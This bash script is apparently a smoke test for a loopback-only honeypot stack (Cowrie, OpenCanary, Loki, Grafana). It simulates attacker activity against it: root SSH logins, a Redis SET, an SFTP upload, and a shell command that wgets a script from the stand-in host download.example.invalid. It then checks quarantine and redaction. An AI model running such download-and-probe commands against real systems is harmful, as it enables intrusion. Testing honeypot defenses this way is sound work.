#!/usr/bin/env bash
# Disposable Linux Docker project. Published test ports bind only to loopback.
set -euo pipefail
cd "$(dirname "$0")/.."
scratch=$(mktemp -d)
export STACK_STATE_DIR="$scratch/data" HEALTH_DIR="$scratch/health"
export PILOT_PERMIT_DIR="$scratch/permit" GRAFANA_PASSWORD_FILE="$scratch/password"
export GRAFANA_PORT=13001 SENSOR_ID=synthetic-sensors SENSOR_REGION=test
export LOKI_SPACES_ENV_FILE="$scratch/spaces.env"
mkdir -p "$PILOT_PERMIT_DIR" "$HEALTH_DIR" "$STACK_STATE_DIR"
sudo install -d -m 0750 -o 473 -g 473 "$STACK_STATE_DIR/alloy"
sudo install -d -m 0750 -o 10001 -g 10001 "$STACK_STATE_DIR/loki"
sudo install -d -m 0750 -o 472 -g 0 "$STACK_STATE_DIR/grafana"
quarantine() { sudo env "STACK_STATE_DIR=$STACK_STATE_DIR" bash scripts/quarantine.sh "$1"; }
quarantine prepare
store="$STACK_STATE_DIR/quarantine"
printf '%s' fixture-only >"$GRAFANA_PASSWORD_FILE"
chmod 0444 "$GRAFANA_PASSWORD_FILE"
cp stack/opencanary.conf "$STACK_STATE_DIR/"
cat >"$LOKI_SPACES_ENV_FILE" <<'ENV'
LOKI_SPACES_ENDPOINT=https://ams3.digitaloceanspaces.com
LOKI_SPACES_BUCKET=synthetic-sensors-storage
LOKI_SPACES_FROM=2026-03-01
AWS_ACCESS_KEY_ID=fixture
AWS_SECRET_ACCESS_KEY=fixture
ENV
cat >"$scratch/test.yaml" <<'YAML'
services:
  cowrie:
    ports: !override ["127.0.0.1:12222:2222"]
  opencanary:
    ports: !override ["127.0.0.1:18080:8080"]
networks:
  sensor-edge:
    driver_opts:
      com.docker.network.bridge.name: hp-test
YAML
project="honeypot-sensors-smoke-$$"
compose() {
  docker compose -p "$project" --profile ssh -f compose.yaml -f compose.sensor.yaml -f "$scratch/test.yaml" "$@"
}
cleanup() {
  status=$?
  if (( status != 0 )); then
    compose ps -a >&2
    compose logs --tail 100 alloy loki grafana >&2
  fi
  compose down -v --remove-orphans
  sudo umount "$store"
  sudo rm -rf -- "$scratch"
}
trap cleanup EXIT
compose -f compose.spaces.yaml run --rm --no-deps loki -config.file=/etc/loki/spaces.yaml -config.expand-env=true -verify-config=true
compose up -d --wait --wait-timeout 180
[[ $(docker inspect -f '{{.HostConfig.RestartPolicy.Name}}:{{.HostConfig.RestartPolicy.MaximumRetryCount}}' "$(compose ps -q opencanary)") == on-failure:5 ]]
compose exec -T opencanary python - <<'PY'
import socket
for port in (8080, 1433, 3306, 3389, 6379):
    with socket.create_connection(("127.0.0.1", port), timeout=3):
        pass
PY
if COMPOSE_PROJECT_NAME="$project" COMPOSE_PROFILES=ssh COMPOSE_FILE="compose.yaml:compose.sensor.yaml:$scratch/test.yaml" \
    bash scripts/synthetic-check.sh; then
  echo "The closed-baseline check must refuse a sensor with a network." >&2
  exit 1
fi
curl --max-time 5 -fsS -A 'fixture-agent' --data 'username=fixture&password=synthetic-secret-marker' \
  http://127.0.0.1:18080/index.html >/dev/null
compose exec -T opencanary python - <<'PY'
import socket
with socket.create_connection(("127.0.0.1", 6379), timeout=3) as connection:
    connection.sendall(b"*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$23\r\nsynthetic-secret-marker\r\n")
    connection.recv(256)
PY
python3 - <<'PY'
import socket
with socket.create_connection(("127.0.0.1", 12222), 5) as connection:
    assert connection.recv(256).startswith(b"SSH-")
PY
# Drive the emulated shell with harmless text files over real SSH and SFTP.
printf '#!/bin/sh\necho synthetic-secret-marker\n' >"$scratch/askpass"
chmod 700 "$scratch/askpass"
export SSH_ASKPASS="$scratch/askpass" SSH_ASKPASS_REQUIRE=force
ssh_options=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR
  -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=10)
shell() { timeout 60 ssh "${ssh_options[@]}" -p 12222 root@127.0.0.1 "$1" </dev/null; }
written=$(shell 'echo written-fixture > /tmp/f; cat /tmp/f')
[[ "$written" == *written-fixture* ]] || { echo "Emulated file write failed: $written" >&2; exit 1; }
shell 'wget http://user:synthetic-secret-marker@download.example.invalid/x.sh' >/dev/null 2>&1 || true
printf 'uploaded-fixture\n' >"$scratch/upload.txt"
printf 'put %s /tmp/upload.txt\n' "$scratch/upload.txt" |
  timeout 60 sftp "${ssh_options[@]}" -P 12222 root@127.0.0.1 >/dev/null || true
written_hash=$(printf 'written-fixture\n' | sha256sum | cut -d ' ' -f 1)
upload_hash=$(sha256sum "$scratch/upload.txt" | cut -d ' ' -f 1)
for attempt in $(seq 1 15); do
  if sudo test -f "$store/$written_hash" && sudo test -f "$store/$upload_hash"; then
    break
  fi
  [[ "$attempt" != 15 ]] || { echo "Captured files are missing." >&2; sudo ls -la "$store" >&2; exit 1; }
  sleep 1
done
# Only Cowrie can see the store. Nothing in it can run.
for service in opencanary alloy loki grafana; do
  if docker inspect -f '{{range .Mounts}}{{println .Source .Destination}}{{end}}' "$(compose ps -q "$service")" | grep -i quarantine; then
    echo "$service can reach the quarantine." >&2
    exit 1
  fi
done
sudo install -m 0755 /bin/true "$store/exec-fixture"
if sudo "$store/exec-fixture" 2>/dev/null; then
  echo "Quarantine allows execution." >&2
  exit 1
fi
sudo touch -d '8 days ago' "$store/exec-fixture"
quarantine expire | python3 -c 'import json, sys; assert json.load(sys.stdin)["quarantine_files"] >= 2'
if sudo test -e "$store/exec-fixture" || ! sudo test -f "$store/$upload_hash"; then
  echo "Quarantine expiry removed the wrong files." >&2
  exit 1
fi
for number in 1 2 3 4; do
  sudo fallocate -l 52M "$store/fill-$number"
  sudo touch -d '1 day ago' "$store/fill-$number"
done
quarantine expire | python3 -c 'import json, sys; assert json.load(sys.stdin)["quarantine_used_pct"] < 60'

grafana=http://127.0.0.1:$GRAFANA_PORT
curl -fsS -u admin:fixture-only "$grafana/api/dashboards/uid/honeypot-multisensor" >/dev/null
for attempt in $(seq 1 30); do
  curl -fsSG -u admin:fixture-only "$grafana/api/datasources/proxy/uid/honeypot-loki/loki/api/v1/query_range" \
    --data-urlencode 'query={job="opencanary",sensor_id="synthetic-sensors",region="test"}' >"$scratch/events"
  curl -fsSG -u admin:fixture-only "$grafana/api/datasources/proxy/uid/honeypot-loki/loki/api/v1/query_range" \
    --data-urlencode 'limit=500' --data-urlencode 'query={job="cowrie",sensor_id="synthetic-sensors",region="test"}' >"$scratch/cowrie-events"
  if python3 - "$scratch/events" "$scratch/cowrie-events" "$written_hash" "$upload_hash" <<'PY'
import json
import sys
from pathlib import Path
raw, cowrie_raw = (Path(name).read_text() for name in sys.argv[1:3])
if "synthetic-secret-marker" in raw + cowrie_raw:
    raise SystemExit(2)
events = [json.loads(row[1]) for stream in json.loads(raw)["data"]["result"] for row in stream["values"]]
required = {"src_ip", "event_type", "honeypot_type", "protocol", "schema_version"}
allowed = required | {"src_port", "dst_port", "path", "user_agent", "username", "redis_command"}
assert all(required <= set(event) <= allowed for event in events)
cowrie = [json.loads(row[1]) for stream in json.loads(cowrie_raw)["data"]["result"] for row in stream["values"]]
def seen(rows, **fields):
    return any(all(row.get(key) == value for key, value in fields.items()) for row in rows)
checks = {
    "HTTP login": seen(events, event_type="3001", username="fixture", path="/index.html", user_agent="fixture-agent"),
    "Redis command": seen(events, protocol="redis", redis_command="SET"),
    "source port": any(event.get("src_port", 0) > 0 for event in events),
    "SSH fingerprint": any(len(row.get("hassh", "")) == 32 for row in cowrie),
    "SSH client": any(row.get("client_version", "").startswith("SSH-2.0-OpenSSH") for row in cowrie),
    "SSH username": seen(cowrie, event_type="cowrie.login.success", username="root"),
    "written file": seen(cowrie, sha256=sys.argv[3], filename="/tmp/f"),
    "uploaded file": seen(cowrie, sha256=sys.argv[4], filename="upload.txt"),
    "download link": seen(cowrie, command="wget http://[REDACTED]@download.example.invalid/x.sh"),
}
missing = [name for name, found in checks.items() if not found]
if missing:
    print("Waiting for: " + ", ".join(missing), file=sys.stderr)
    raise SystemExit(1)
PY
  then
    break
  else
    status=$?
    [[ "$status" == 1 && "$attempt" != 30 ]] || exit 1
  fi
  sleep 2
done
curl -fsS -u admin:fixture-only "$grafana/api/dashboards/uid/honeypot-intelligence" >"$scratch/intelligence"
GRAFANA="$grafana" python3 - "$scratch/intelligence" <<'PY'
import base64, json, os, sys, time, urllib.parse, urllib.request
from pathlib import Path
auth = "Basic " + base64.b64encode(b"admin:fixture-only").decode()
for panel in json.loads(Path(sys.argv[1]).read_text())["dashboard"]["panels"]:
    query = panel["targets"][0]["expr"].replace("${sensor_id:regex}", "synthetic-sensors").replace("$__range", "10m")
    kind = "query" if panel["type"] == "table" else "query_range"
    url = (os.environ["GRAFANA"] + "/api/datasources/proxy/uid/honeypot-loki/loki/api/v1/" + kind + "?"
           + urllib.parse.urlencode({"query": query}))
    with urllib.request.urlopen(urllib.request.Request(url, headers={"Authorization": auth}), timeout=20) as reply:
        rows = json.load(reply)["data"]["result"]
    # No health timer runs in this disposable project.
    assert rows or panel["title"].startswith("Quarantine"), "No rows for panel: " + panel["title"]
PY
python3 - "$STACK_STATE_DIR/opencanary.conf" <<'PY'
import json
import sys
from pathlib import Path
path = Path(sys.argv[1])
config = json.loads(path.read_text())
config["http.enabled"] = False
path.write_text(json.dumps(config))
PY
compose up -d --wait --wait-timeout 90 --force-recreate opencanary
compose exec -T opencanary python - <<'PY'
import socket
with socket.create_connection(("127.0.0.1", 3306), timeout=3):
    pass
try:
    with socket.create_connection(("127.0.0.1", 8080), timeout=3):
        pass
except ConnectionRefusedError:
    pass
else:
    raise AssertionError("Disabled HTTP listener accepted a connection")
PY
echo "PASS: public overlay startup, five listeners, independent HTTP toggle, SSH banner, Loki Spaces config, redacted telemetry, file capture and bounded quarantine"
